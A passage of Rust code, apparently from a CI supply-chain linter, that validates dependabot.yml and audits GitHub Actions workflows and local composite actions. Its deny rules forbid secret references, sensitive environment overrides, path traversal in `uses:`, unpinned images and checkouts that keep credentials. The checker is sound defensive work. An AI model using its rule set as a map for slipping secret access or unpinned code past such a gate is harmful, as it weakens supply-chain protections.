        let indent = clean.len() - clean.trim_start_matches(' ').len();
        tokens.push((indent, trimmed.to_string(), line_no));
    }

    let mut version: Option<String> = None;
    let mut saw_updates = false;
    let mut in_updates = false;
    let mut update_dash_indent: Option<usize> = None;
    let mut item_map_indent: Option<usize> = None;
    let mut updates: Vec<DepUpdateEntry> = Vec::new();
    let mut sub_ctx = DepSubCtx::None;

    let apply_update_kv = |upd: &mut DepUpdateEntry,
                           key: &str,
                           val: &str,
                           line_no: usize,
                           ctx: &mut DepSubCtx,
                           map_ind: usize,
                           errs: &mut Vec<String>| {
        *ctx = DepSubCtx::None;
        if !upd.seen_keys.insert(key.to_string()) {
            errs.push(format!(
                "dependabot.yml:{line_no}: duplicate update key `{key}`"
            ));
            return;
        }
        match key {
            "package-ecosystem" => upd.ecosystem = Some(unquote_yaml_scalar(val)),
            "directory" => upd.directory = Some(unquote_yaml_scalar(val)),
            "target-branch" => upd.target_branch = Some(unquote_yaml_scalar(val)),
            "open-pull-requests-limit" => upd.open_pr_limit = Some(unquote_yaml_scalar(val)),
            "schedule" if val.is_empty() => *ctx = DepSubCtx::Schedule(map_ind),
            "commit-message" if val.is_empty() => *ctx = DepSubCtx::CommitMessage(map_ind),
            "groups" if val.is_empty() => {
                *ctx = DepSubCtx::Groups {
                    base_indent: map_ind,
                    group_indent: None,
                    current_group: None,
                    patterns_indent: None,
                    update_types_indent: None,
                };
            }
            "ignore" if val.is_empty() => {
                *ctx = DepSubCtx::Ignore {
                    base_indent: map_ind,
                };
            }
            _ => errs.push(format!(
                "dependabot.yml:{line_no}: unexpected update key `{key}`"
            )),
        }
    };
    for (indent, trimmed, line_no) in tokens {
        if indent == 0 {
            in_updates = false;
            sub_ctx = DepSubCtx::None;
            match split_yaml_kv(&trimmed) {
                Some((k, v)) if k == "version" => {
                    if version.replace(unquote_yaml_scalar(&v)).is_some() {
                        errs.push(format!("dependabot.yml:{line_no}: duplicate `version`"));
                    }
                }
                Some((k, v)) if k == "updates" && v.is_empty() => {
                    if saw_updates {
                        errs.push(format!("dependabot.yml:{line_no}: duplicate `updates`"));
                    }
                    saw_updates = true;
                    in_updates = true;
                }
                _ => errs.push(format!(
                    "dependabot.yml:{line_no}: unexpected top-level entry `{trimmed}`"
                )),
            }
            continue;
        }
        if !in_updates {
            errs.push(format!(
                "dependabot.yml:{line_no}: unexpected indented entry `{trimmed}` outside `updates`"
            ));
            continue;
        }
        if update_dash_indent.is_none() && (trimmed == "-" || trimmed.starts_with("- ")) {
            update_dash_indent = Some(indent);
        }
        if Some(indent) == update_dash_indent && (trimmed == "-" || trimmed.starts_with("- ")) {
            updates.push(DepUpdateEntry::default());
            item_map_indent = None;
            sub_ctx = DepSubCtx::None;
            let rest = trimmed[1..].trim();
            if !rest.is_empty() {
                let derived_map_indent = indent + 2;
                item_map_indent = Some(derived_map_indent);
                if let Some((k, v)) = split_yaml_kv(rest) {
                    let upd = updates.last_mut().unwrap();
                    apply_update_kv(upd, &k, &v, line_no, &mut sub_ctx, derived_map_indent, errs);
                } else {
                    errs.push(format!(
                        "dependabot.yml:{line_no}: malformed update entry `{trimmed}`"
                    ));
                }
            }
            continue;
        }

        let Some(upd) = updates.last_mut() else {
            errs.push(format!(
                "dependabot.yml:{line_no}: entry `{trimmed}` does not belong to an update item"
            ));
            continue;
        };
        let map_ind = *item_map_indent.get_or_insert(indent);
        if indent == map_ind {
            if let Some((k, v)) = split_yaml_kv(&trimmed) {
                apply_update_kv(upd, &k, &v, line_no, &mut sub_ctx, map_ind, errs);
            } else {
                errs.push(format!(
                    "dependabot.yml:{line_no}: expected key-value `{trimmed}`"
                ));
            }
            continue;
        }
        match &mut sub_ctx {
            DepSubCtx::Schedule(base) if indent > *base => match split_yaml_kv(&trimmed) {
                Some((k, v)) if k == "interval" => {
                    if upd
                        .schedule_interval
                        .replace(unquote_yaml_scalar(&v))
                        .is_some()
                    {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: duplicate schedule key `interval`"
                        ));
                    }
                }
                Some((k, v)) if k == "day" => {
                    let val = unquote_yaml_scalar(&v);
                    if !DEPENDABOT_ALLOWED_DAYS.contains(&val.as_str()) {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: `schedule.day` value `{val}` is not allowed (allowlist: monday..sunday lowercase)"
                        ));
                    }
                    if upd.schedule_day.replace(val).is_some() {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: duplicate schedule key `day`"
                        ));
                    }
                }
                Some((k, v)) if k == "time" => {
                    let val = unquote_yaml_scalar(&v);
                    if !is_valid_schedule_time(&val) {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: `schedule.time` value `{val}` must be 24h `HH:MM` in 00:00..23:59"
                        ));
                    }
                    if upd.schedule_time.replace(val).is_some() {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: duplicate schedule key `time`"
                        ));
                    }
                }
                Some((k, v)) if k == "timezone" => {
                    let val = unquote_yaml_scalar(&v);
                    if !DEPENDABOT_ALLOWED_TIMEZONES.contains(&val.as_str()) {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: `schedule.timezone` value `{val}` is not allowed (allowlist: Asia/Seoul)"
                        ));
                    }
                    if upd.schedule_timezone.replace(val).is_some() {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: duplicate schedule key `timezone`"
                        ));
                    }
                }
                _ => errs.push(format!(
                    "dependabot.yml:{line_no}: unexpected schedule entry `{trimmed}`"
                )),
            },
            DepSubCtx::CommitMessage(base) if indent > *base => match split_yaml_kv(&trimmed) {
                Some((k, v)) if k == "prefix" => {
                    if upd.commit_prefix.replace(unquote_yaml_scalar(&v)).is_some() {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: duplicate commit-message key `prefix`"
                        ));
                    }
                }
                _ => errs.push(format!(
                    "dependabot.yml:{line_no}: unexpected commit-message entry `{trimmed}`"
                )),
            },
            DepSubCtx::Groups {
                base_indent,
                group_indent,
                current_group,
                patterns_indent,
                update_types_indent,
            } if indent > *base_indent => {
                let g_ind = *group_indent.get_or_insert(indent);
                if indent == g_ind {
                    match split_yaml_kv(&trimmed) {
                        Some((gname, v)) if v.is_empty() => {
                            if upd.groups.contains_key(&gname) {
                                errs.push(format!(
                                    "dependabot.yml:{line_no}: duplicate group `{gname}`"
                                ));
                            }
                            upd.groups.entry(gname.clone()).or_default();
                            upd.group_update_types.entry(gname.clone()).or_default();
                            *current_group = Some(gname);
                            *patterns_indent = None;
                            *update_types_indent = None;
                        }
                        _ => errs.push(format!(
                            "dependabot.yml:{line_no}: malformed group header `{trimmed}`"
                        )),
                    }
                } else if let Some(gname) = current_group.clone() {
                    if let Some(pi) = *patterns_indent {
                        if trimmed.starts_with("- ") && indent >= pi {
                            let pat = unquote_yaml_scalar(trimmed[2..].trim());
                            if !pat.is_empty() {
                                upd.groups.entry(gname).or_default().push(pat);
                            }
                            continue;
                        }
                        if indent > pi {
                            errs.push(format!(
                                "dependabot.yml:{line_no}: unexpected group pattern entry `{trimmed}`"
                            ));
                            continue;
                        }
                        *patterns_indent = None;
                    }
                    if let Some(ui) = *update_types_indent {
                        if trimmed.starts_with("- ") && indent >= ui {
                            let ut = unquote_yaml_scalar(trimmed[2..].trim());
                            if !DEPENDABOT_ALLOWED_UPDATE_TYPES.contains(&ut.as_str()) {
                                errs.push(format!(
                                    "dependabot.yml:{line_no}: `groups.<name>.update-types` value `{ut}` is not allowed (allowlist: minor, patch; major rejected)"
                                ));
                            } else {
                                upd.group_update_types.entry(gname).or_default().push(ut);
                            }
                            continue;
                        }
                        if indent > ui {
                            errs.push(format!(
                                "dependabot.yml:{line_no}: unexpected update-types entry `{trimmed}`"
                            ));
                            continue;
                        }
                        *update_types_indent = None;
                    }
                    match split_yaml_kv(&trimmed) {
                        Some((k, v)) if k == "patterns" && v.is_empty() => {
                            *patterns_indent = Some(indent);
                        }
                        Some((k, v)) if k == "update-types" && v.is_empty() => {
                            *update_types_indent = Some(indent);
                        }
                        _ => errs.push(format!(
                            "dependabot.yml:{line_no}: unexpected group entry `{trimmed}` (allowlist: patterns, update-types)"
                        )),
                    }
                }
            }
            DepSubCtx::Ignore { base_indent } if indent > *base_indent => {
                if let Some(item) = trimmed.strip_prefix("- ") {
                    match split_yaml_kv(item.trim()) {
                        Some((k, v)) if k == "dependency-name" => {
                            let name = unquote_yaml_scalar(&v);
                            if !DEPENDABOT_ALLOWED_IGNORE_DEPENDENCIES.contains(&name.as_str()) {
                                errs.push(format!(
                                    "dependabot.yml:{line_no}: `ignore.dependency-name` value `{name}` is not allowed (allowlist: klaw-*, ksem-*)"
                                ));
                            } else {
                                upd.ignore_dependencies.push(name);
                            }
                        }
                        _ => errs.push(format!(
                            "dependabot.yml:{line_no}: `ignore` item must be `- dependency-name: ...` (allowlist: dependency-name): `{trimmed}`"
                        )),
                    }
                } else {
                    errs.push(format!(
                        "dependabot.yml:{line_no}: `ignore` item only allows `- dependency-name: ...` (additional keys forbidden): `{trimmed}`"
                    ));
                }
            }
            _ => errs.push(format!(
                "dependabot.yml:{line_no}: unexpected nested entry `{trimmed}`"
            )),
        }
    }

    if version.as_deref() != Some("2") {
        errs.push(format!(
            "dependabot.yml missing uncommented `version: 2` (got {version:?})"
        ));
    }
    if updates.len() != 2 {
        errs.push(format!(
            "dependabot.yml must define exactly 2 uncommented update entries (got {})",
            updates.len()
        ));
    }
    // klaw-spec#45 follow-up parity: every `groups.<name>` entry must declare at
    // least one `patterns` item; a pattern-less group fails closed like the
    // klaw-parser check.sh [7/7] and klaw-web/klaw-infra supply-chain gates.
    for upd in &updates {
        for (gname, pats) in &upd.groups {
            if pats.is_empty() {
                errs.push(format!("dependabot.yml: group `{gname}` has no patterns"));
            }
        }
    }

    let check_entry = |eco_name: &str,
                       want_prefix: &str,
                       errs: &mut Vec<String>|
     -> Option<&DepUpdateEntry> {
        let matched: Vec<&DepUpdateEntry> = updates
            .iter()
            .filter(|u| u.ecosystem.as_deref() == Some(eco_name))
            .collect();
        if matched.len() != 1 {
            errs.push(format!(
                "dependabot.yml missing unique uncommented `package-ecosystem: \"{eco_name}\"` (found {})",
                matched.len()
            ));
            return None;
        }
        let u = matched[0];
        if u.directory.as_deref() != Some("/") {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must pin `directory: \"/\"` (got {:?})",
                u.directory
            ));
        }
        if u.target_branch.as_deref() != Some("develop") {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must pin `target-branch: \"develop\"` (got {:?})",
                u.target_branch
            ));
        }
        if u.schedule_interval.as_deref() != Some("weekly") {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must set `schedule.interval: \"weekly\"` (got {:?})",
                u.schedule_interval
            ));
        }
        let limit_ok = u
            .open_pr_limit
            .as_deref()
            .and_then(|s| s.parse::<u32>().ok())
            .is_some_and(|n| (1..=10).contains(&n));
        if !limit_ok {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must set `open-pull-requests-limit` in 1..=10 (got {:?})",
                u.open_pr_limit
            ));
        }
        if u.commit_prefix.as_deref() != Some(want_prefix) {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must set `commit-message.prefix: \"{want_prefix}\"` (got {:?})",
                u.commit_prefix
            ));
        }
        Some(u)
    };

    if let Some(cargo_entry) = check_entry("cargo", "chore(deps)", errs) {
        match cargo_entry.groups.get("rustcrypto-digest") {
            Some(pats) => {
                for req_pat in ["sha2", "md-5"] {
                    if !pats.iter().any(|p| p == req_pat) {
                        errs.push(format!(
                            "dependabot.yml `rustcrypto-digest` group missing uncommented pattern `{req_pat}`"
                        ));
                    }
                }
            }
            None => errs.push(
                "dependabot.yml `cargo` missing uncommented `groups.rustcrypto-digest`".into(),
            ),
        }
    }
    let _ = check_entry("github-actions", "ci(deps)", errs);
}

#[derive(Debug, Default)]
struct PendingStep {
    dash_indent: usize,
    key_indent: Option<usize>,
    in_with_block: bool,
    with_child_indent: Option<usize>,
    saw_with_key: bool,
    malformed_with: bool,
    checkout_line: Option<usize>,
    with_persist_false_count: usize,
    with_persist_bad_values: Vec<(usize, String)>,
    misplaced_persist_lines: Vec<usize>,
    with_paths: Vec<(usize, String)>,
    misplaced_paths: Vec<(usize, String)>,
    job: Option<String>,
    rust_cache_uses_line: Option<usize>,
    with_key_values: Vec<(usize, String)>,
    with_key_malformed_lines: Vec<usize>,
}

#[derive(Debug, Default)]
struct RustCacheKeyObservation {
    uses_line: usize,
    job: Option<String>,
    keys: Vec<(usize, String)>,
    malformed: bool,
}

impl PendingStep {
    fn record_direct_with_kv(&mut self, line_no: usize, wk: &str, wv: &str) {
        let wt = wv.trim();
        if wk.eq_ignore_ascii_case("persist-credentials") {
            if wk == "persist-credentials" && wt == "false" {
                self.with_persist_false_count += 1;
            } else if wk == "persist-credentials" {
                self.with_persist_bad_values.push((line_no, wv.to_string()));
            } else {
                self.with_persist_bad_values
                    .push((line_no, format!("{wk}: {wv}")));
            }
        } else if wk.eq_ignore_ascii_case("path") {
            if wk != "path" {
                self.malformed_with = true;
            }
            self.with_paths.push((line_no, wv.to_string()));
        } else if wk.eq_ignore_ascii_case("key") {
            if wk != "key" {
                self.with_key_malformed_lines.push(line_no);
            } else {
                let decoded = decode_yaml_double_quoted_line(wt);
                let unquoted = unquote_yaml_scalar(&decoded);
                if unquoted.starts_with('{') || unquoted.starts_with('[') {
                    self.with_key_malformed_lines.push(line_no);
                } else {
                    self.with_key_values.push((line_no, unquoted));
                }
            }
        } else if wt.starts_with('{') {
            let mut nested = Vec::new();
            let mut dummy_errs = Vec::new();
            collect_yaml_flow_kvs(wt, "", line_no, &mut nested, &mut dummy_errs);
            for (nk, nv) in nested {
                if nk.eq_ignore_ascii_case("persist-credentials") {
                    self.misplaced_persist_lines.push(line_no);
                }
                if nk.eq_ignore_ascii_case("path") {
                    self.misplaced_paths.push((line_no, nv));
                }
                if nk.eq_ignore_ascii_case("key") {
                    self.with_key_malformed_lines.push(line_no);
                }
            }
        }
    }

    fn record_misplaced_line_kvs(&mut self, line_no: usize, line_kvs: &[(String, String)]) {
        for (k, v) in line_kvs {
            if k.eq_ignore_ascii_case("persist-credentials") {
                self.misplaced_persist_lines.push(line_no);
            }
            if k.eq_ignore_ascii_case("path") {
                self.misplaced_paths.push((line_no, v.clone()));
            }
            if k.eq_ignore_ascii_case("key") {
                self.with_key_malformed_lines.push(line_no);
            }
        }
    }
}

fn finalize_step(
    name: &str,
    check_non_root_path: bool,
    pending: &mut Option<PendingStep>,
    rust_cache_obs: &mut Vec<RustCacheKeyObservation>,
    errs: &mut Vec<String>,
) {
    let Some(ps) = pending.take() else {
        return;
    };
    if name == "ci.yml" {
        if let Some(uses_line) = ps.rust_cache_uses_line {
            rust_cache_obs.push(RustCacheKeyObservation {
                uses_line,
                job: ps.job.clone(),
                keys: ps.with_key_values.clone(),
                malformed: ps.malformed_with || !ps.with_key_malformed_lines.is_empty(),
            });
        }
    }
    let Some(uses_line) = ps.checkout_line else {
        return;
    };
    if ps.malformed_with {
        errs.push(format!(
            "{name}:{uses_line}: duplicate or malformed `with:` mapping on `actions/checkout` step is forbidden"
        ));
    }
    for (bad_line, bad_val) in &ps.with_persist_bad_values {
        errs.push(format!(
            "{name}:{bad_line}: `actions/checkout` must set boolean `persist-credentials: false` under `with:` (got `{bad_val}`)"
        ));
    }
    for mis_line in &ps.misplaced_persist_lines {
        errs.push(format!(
            "{name}:{mis_line}: `persist-credentials` on `actions/checkout` step must be a direct child of `with:` (wrong parent key)"
        ));
    }
    if ps.with_persist_false_count > 1 {
        errs.push(format!(
            "{name}:{uses_line}: duplicate `persist-credentials` key under `with:` on `actions/checkout` step is forbidden"
        ));
    }
    if ps.with_persist_false_count != 1
        || !ps.with_persist_bad_values.is_empty()
        || ps.malformed_with
    {
        errs.push(format!(
            "{name}:{uses_line}: `actions/checkout` step missing `persist-credentials: false`"
        ));
    }
    if check_non_root_path {
        for (p_line, p_val) in ps.with_paths.iter().chain(ps.misplaced_paths.iter()) {
            if !is_repo_root_working_dir(p_val) {
                errs.push(format!(
                    "{name}:{p_line}: non-root `actions/checkout` `path: {p_val}` is forbidden"
                ));
            }
        }
    }
}

fn close_step_if_exited(
    name: &str,
    check_non_root_path: bool,
    pending: &mut Option<PendingStep>,
    rust_cache_obs: &mut Vec<RustCacheKeyObservation>,
    indent: usize,
    errs: &mut Vec<String>,
) {
    if pending.as_ref().is_some_and(|ps| indent <= ps.dash_indent) {
        finalize_step(name, check_non_root_path, pending, rust_cache_obs, errs);
    }
}

fn open_pending_step(indent: usize, clean: &str, pending: &mut Option<PendingStep>) {
    let after_dash = clean
        .trim_start_matches(' ')
        .strip_prefix('-')
        .unwrap_or("")
        .trim_start_matches(' ');
    let malformed = after_dash == "-" || after_dash.starts_with("- ");
    let key_indent = if after_dash.is_empty() || malformed {
        None
    } else {
        Some(clean.len() - after_dash.len())
    };
    *pending = Some(PendingStep {
        dash_indent: indent,
        key_indent,
        malformed_with: malformed,
        ..Default::default()
    });
}

#[allow(clippy::too_many_arguments)]
fn observe_step_line(
    ps: &mut PendingStep,
    line_no: usize,
    indent: usize,
    is_step_dash: bool,
    clean: &str,
    top_cur: &str,
    line_kvs: &[(String, String)],
    checkout_on_line: bool,
    name: &str,
    errs: &mut Vec<String>,
) {
    let (line_key_col, is_nested_seq) = if indent == ps.dash_indent && is_step_dash {
        let after_dash = clean
            .trim_start_matches(' ')
            .strip_prefix('-')
            .unwrap_or("")
            .trim_start_matches(' ');
        if after_dash.is_empty() {
            return;
        }
        let nested = after_dash == "-" || after_dash.starts_with("- ");
        (clean.len() - after_dash.len(), nested)
    } else {
        if !is_step_dash && ps.key_indent.is_none() {
            ps.key_indent = Some(indent);
        }
        (indent, is_step_dash)
    };

    if checkout_on_line {
        if ps.checkout_line.is_some() {
            errs.push(format!(
                "{name}:{line_no}: duplicate `uses:` on `actions/checkout` step is forbidden"
            ));
            ps.malformed_with = true;
        }
        if is_nested_seq || Some(line_key_col) != ps.key_indent {
            ps.malformed_with = true;
        }
        ps.checkout_line = Some(line_no);
    }

    let Some(step_ki) = ps.key_indent else {
        if checkout_on_line {
            ps.malformed_with = true;
        }
        return;
    };

    if line_key_col < step_ki {
        ps.in_with_block = false;
        ps.with_child_indent = None;
        ps.malformed_with = true;
        ps.record_misplaced_line_kvs(line_no, line_kvs);
        return;
    }

    if line_key_col == step_ki {
        ps.in_with_block = false;
        ps.with_child_indent = None;
        if !is_nested_seq && !top_cur.starts_with('{') {
            if let Some((top_k, top_v)) = split_yaml_kv(top_cur) {
                if top_k.eq_ignore_ascii_case("with") {
                    if ps.saw_with_key || top_k != "with" {
                        ps.malformed_with = true;
                    }
                    ps.saw_with_key = true;
                    let vt = top_v.trim();
                    if vt.is_empty() {
                        ps.in_with_block = true;
                        ps.with_child_indent = None;
                    } else if vt.starts_with('{') {
                        if !flow_braces_balanced(vt) || vt.len() < 2 {
                            ps.malformed_with = true;
                        } else {
                            for item in split_flow_items(&vt[1..vt.len() - 1]) {
                                let ic = strip_yaml_node_props(item);
                                let ic_dec = decode_yaml_double_quoted_line(ic);
                                if let Some((wk, wv)) = split_yaml_kv(&ic_dec) {
                                    let raw_wk = ic.split(':').next().unwrap_or("").trim();
                                    if raw_wk.starts_with('"')
                                        || raw_wk.starts_with('\'')
                                        || ic[..ic.find(':').unwrap_or(0)].ends_with(' ')
                                    {
                                        errs.push(format!(
                                            "{name}:{line_no}: non-canonical quoted or spaced YAML key `{raw_wk}` is not allowed"
                                        ));
                                    }
                                    ps.record_direct_with_kv(line_no, &wk, &wv);
                                } else {
                                    ps.malformed_with = true;
                                }
                            }
                        }
                    } else {
                        ps.malformed_with = true;
                    }
                    return;
                }
            }
        }
        ps.record_misplaced_line_kvs(line_no, line_kvs);
        return;
    }

    if ps.in_with_block {
        if is_nested_seq || top_cur.starts_with('{') {
            ps.malformed_with = true;
            ps.record_misplaced_line_kvs(line_no, line_kvs);
            return;
        }
        if let Some((wk, wv)) = split_yaml_kv(top_cur) {
            let w_indent = *ps.with_child_indent.get_or_insert(line_key_col);
            if line_key_col == w_indent {
                ps.record_direct_with_kv(line_no, &wk, &wv);
            } else {
                if line_key_col < w_indent {
                    ps.malformed_with = true;
                }
                ps.record_misplaced_line_kvs(line_no, line_kvs);
            }
        } else {
            ps.malformed_with = true;
        }
    } else {
        ps.record_misplaced_line_kvs(line_no, line_kvs);
    }
}

fn audit_local_action_file(
    root: &Path,
    action_file: &Path,
    visited: &mut BTreeSet<PathBuf>,
    errs: &mut Vec<String>,
) {
    let canon = fs::canonicalize(action_file).unwrap_or_else(|_| action_file.to_path_buf());
    if !visited.insert(canon) {
        return;
    }
    let rel = action_file
        .strip_prefix(root)
        .unwrap_or(action_file)
        .to_string_lossy()
        .replace('\\', "/");
    let Ok(text) = fs::read_to_string(action_file) else {
        errs.push(format!("missing local action manifest `{rel}`"));
        return;
    };
    let _ = fold_yaml_document_and_audit_secrets(&rel, &text, errs);
    // 로컬 액션은 ci.yml 스텝에서 실행되므로 run 블록까지 ci.yml과 같은 strict
    // 규칙으로 감사한다. composite가 아닌 실행 방식(node/docker)은 내부 코드를
    // 정적으로 감사할 수 없어 거부한다.
    let mut in_block_scalar: Option<(usize, bool)> = None;
    let mut run_ctl = ShellControlState::default();
    let mut in_env_block_indent: Option<usize> = None;
    let mut pending_step: Option<PendingStep> = None;
    let mut block_expr_state = false;
    let mut saw_using_composite = false;
    let mut saw_using = false;
    for (idx, raw) in text.lines().enumerate() {
        let line_no = idx + 1;
        if raw.contains('\t') {
            errs.push(format!("{rel}:{line_no}: tab indentation is forbidden"));
            continue;
        }
        let indent = raw.len() - raw.trim_start_matches(' ').len();
        if let Some((b_indent, is_run_block)) = in_block_scalar {
            if raw.trim().is_empty() || indent > b_indent {
                if has_secrets_context_ref_state(raw.trim(), &mut block_expr_state) {
                    errs.push(format!(
                        "{rel}:{line_no}: `secrets.*` reference is forbidden in local actions"
                    ));
                }
                if is_run_block {
                    let mut dummy_rev = false;
                    let mut dummy_gov_rev = None;
                    let mut dummy_supply = false;
                    audit_ci_run_script_line(
                        &rel,
                        line_no,
                        raw,
                        &mut dummy_rev,
                        &mut dummy_gov_rev,
                        &mut dummy_supply,
                        &mut run_ctl,
                        true,
                        errs,
                    );
                }
                continue;
            }
            in_block_scalar = None;
            if is_run_block {
                flush_unterminated_run_continuation(&rel, &mut run_ctl, errs);
            }
        }
        let clean = strip_yaml_comment(raw).trim_end();
        let trimmed = clean.trim();
        if trimmed.is_empty() {
            continue;
        }
        let decoded_line = decode_yaml_double_quoted_line(trimmed);
        if has_secrets_context_ref(trimmed) || has_secrets_context_ref(&decoded_line) {
            errs.push(format!(
                "{rel}:{line_no}: `secrets.*` reference is forbidden in local actions"
            ));
        }
        if matches!(trimmed, "---" | "...") || trimmed.starts_with('?') {
            errs.push(format!(
                "{rel}:{line_no}: multi-doc or complex-key YAML `{trimmed}` is not allowed"
            ));
            continue;
        }
        close_step_if_exited(&rel, true, &mut pending_step, &mut Vec::new(), indent, errs);
        if let Some(e_indent) = in_env_block_indent {
            if indent <= e_indent {
                in_env_block_indent = None;
            }
        }
        let is_step_dash = trimmed == "-" || trimmed.starts_with("- ");
        if is_step_dash && pending_step.is_none() {
            open_pending_step(indent, clean, &mut pending_step);
        }
        let mut cur = trimmed;
        while cur == "-" || cur.starts_with("- ") {
            cur = cur[1..].trim();
        }
        if has_yaml_anchor_or_tag(cur) || cur.starts_with('*') {
            errs.push(format!(
                "{rel}:{line_no}: YAML anchor/alias/tag `{cur}` is not allowed"
            ));
        }
        cur = strip_yaml_node_props(cur);
        let decoded_cur = decode_yaml_double_quoted_line(cur);
        let mut line_kvs = Vec::new();
        let mut starts_block: Option<bool> = None;
        if cur.starts_with('{') {
            if is_step_dash {
                errs.push(format!(
                    "{rel}:{line_no}: flow-mapping step `{cur}` is not allowed in local actions"
                ));
            }
            collect_yaml_flow_kvs(&decoded_cur, &rel, line_no, &mut line_kvs, errs);
        } else if let Some((k, v)) = split_yaml_kv(&decoded_cur) {
            let raw_key_part = cur.split(':').next().unwrap_or("").trim();
            if raw_key_part.starts_with('"')
                || raw_key_part.starts_with('\'')
                || cur[..cur.find(':').unwrap_or(0)].ends_with(' ')
            {
                errs.push(format!(
                    "{rel}:{line_no}: non-canonical quoted or spaced YAML key `{raw_key_part}` is not allowed"
                ));
            }
            if k == "<<" {
                errs.push(format!(
                    "{rel}:{line_no}: YAML merge key `<<` is not allowed in local actions"
                ));
                continue;
            }
            if v.starts_with('{') {
                collect_yaml_flow_kvs(&v, &rel, line_no, &mut line_kvs, errs);
            } else if k != "uses" && k != "image" && is_yaml_block_scalar_header(&v) {
                if k == "run" && v.starts_with('>') {
                    errs.push(format!(
                        "{rel}:{line_no}: folded block-scalar `run: {v}` is forbidden"
                    ));
                }
                starts_block = Some(k == "run");
            }
            line_kvs.insert(0, (k, v));
        }
        let line_kvs_for_step = line_kvs.clone();
        let mut checkout_on_line = false;
        for (k, v) in line_kvs {
            if k == "uses" {
                if verify_uses_target(root, &rel, line_no, &v, visited, errs) {
                    checkout_on_line = true;
                }
            } else if k == "image" {
                let img = unquote_yaml_scalar(&v);
                if img != "docker" && !img.starts_with("Dockerfile") && !is_digest_pinned_image(&v)
                {
                    errs.push(format!(
                        "{rel}:{line_no}: unpinned container/service image `{img}` (expected `@sha256:<64-hex>`)"
                    ));
                }
            } else if k == "using" {
                saw_using = true;
                if unquote_yaml_scalar(&v) == "composite" {
                    saw_using_composite = true;
                } else {
                    errs.push(format!(
                        "{rel}:{line_no}: local action `using: {v}` is forbidden (only auditable `composite` local actions are allowed)"
                    ));
                }
            } else if k == "run" && !is_yaml_block_scalar_header(&v) {
                if v.trim().is_empty() {
                    errs.push(format!(
                        "{rel}:{line_no}: multi-line plain `run:` without `|` literal block header is forbidden"
                    ));
                } else {
                    let u_run = unquote_yaml_scalar(&v);
                    let mut inline_ctl = ShellControlState {
                        block_content_indent: Some(0),
                        ..Default::default()
                    };
                    let mut dummy_rev = false;
                    let mut dummy_gov_rev = None;
                    let mut dummy_supply = false;
                    for sub_line in u_run.lines() {
                        audit_ci_run_script_line(
                            &rel,
                            line_no,
                            sub_line,
                            &mut dummy_rev,
                            &mut dummy_gov_rev,
                            &mut dummy_supply,
                            &mut inline_ctl,
                            true,
                            errs,
                        );
                    }
                    flush_unterminated_run_continuation(&rel, &mut inline_ctl, errs);
                }
            } else if k == "shell" && !is_allowed_ci_shell_spec(&v) {
                errs.push(format!(
                    "{rel}:{line_no}: custom or non-executing `shell: {v}` is forbidden in local actions"
                ));
            } else if k == "working-directory" && !is_repo_root_working_dir(&v) {
                errs.push(format!(
                    "{rel}:{line_no}: non-root `working-directory: {v}` is forbidden in local actions"
                ));
            } else if k == "env" {
                if v.trim().is_empty() {
                    in_env_block_indent = Some(indent);
                } else if !v.trim().starts_with('{') {
                    errs.push(format!(
                        "{rel}:{line_no}: scalar `env: {v}` is forbidden in local actions"
                    ));
                }
            } else if (in_env_block_indent.is_some() || decoded_cur.contains("env:"))
                && is_sensitive_gate_env_var(&k)
            {
                errs.push(format!(
                    "{rel}:{line_no}: overriding sensitive environment variable `{k}` via `env:` is forbidden in local actions"
                ));
            }
        }
        if let Some(ps) = &mut pending_step {
            observe_step_line(
                ps,
                line_no,
                indent,
                is_step_dash,
                clean,
                &decoded_cur,
                &line_kvs_for_step,
                checkout_on_line,
                &rel,
                errs,
            );
        } else if checkout_on_line {
            errs.push(format!(
                "{rel}:{line_no}: `actions/checkout` step missing `persist-credentials: false`"
            ));
        }
        if let Some(is_run) = starts_block {
            in_block_scalar = Some((indent, is_run));
            run_ctl = ShellControlState::default();
            block_expr_state = false;
        }
    }
    if let Some((_, is_run_block)) = in_block_scalar {
        if is_run_block {
            flush_unterminated_run_continuation(&rel, &mut run_ctl, errs);
        }
    }
    finalize_step(&rel, true, &mut pending_step, &mut Vec::new(), errs);
    if !saw_using || !saw_using_composite {
        errs.push(format!(
            "{rel}: local action must declare `runs.using: composite` (unauditable local actions are forbidden)"
        ));
    }
}

fn verify_uses_target(
    root: &Path,
    name: &str,
    line_no: usize,
    raw_val: &str,
    visited: &mut BTreeSet<PathBuf>,
    errs: &mut Vec<String>,
) -> bool {
    let decoded_val = decode_yaml_double_quoted_line(raw_val);
    let target = unquote_yaml_scalar(&decoded_val);
    if let Some(docker_img) = target.strip_prefix("docker://") {
        if !is_digest_pinned_image(docker_img) {
            errs.push(format!(
                "{name}:{line_no}: unpinned container/service image `{target}` (expected `@sha256:<64-hex>`)"
            ));
        }
        return false;
    }
    if target.starts_with("./") {
        if target.contains("..") {
            errs.push(format!(
                "{name}:{line_no}: path traversal in local `uses: {target}` is forbidden"
            ));
            return false;
        }
        let rel = target.trim_start_matches("./");
        let local_path = root.join(rel);
        let is_local_workflow = rel.starts_with(".github/workflows/")
            && matches!(
                Path::new(rel).extension().and_then(|x| x.to_str()),
                Some("yml") | Some("yaml")
            );
        if is_local_workflow {
            if !local_path.is_file() {
                errs.push(format!(
                    "{name}:{line_no}: local reusable workflow `{target}` missing"
                ));
            }
            return false;
        }
        if local_path.is_file() {
            audit_local_action_file(root, &local_path, visited, errs);
        } else {
            let yml = local_path.join("action.yml");
            let yaml = local_path.join("action.yaml");
            if yml.is_file() {
                audit_local_action_file(root, &yml, visited, errs);
            } else if yaml.is_file() {
                audit_local_action_file(root, &yaml, visited, errs);
            } else {
                errs.push(format!(
                    "{name}:{line_no}: local action `{target}` missing action.yml/action.yaml"
                ));
            }
        }
        return false;
    }
    match target.rsplit_once('@') {
        Some((act, sha)) if act.contains('/') && is_lower_hex_40(sha) => {
            let lower = act.trim().to_ascii_lowercase();
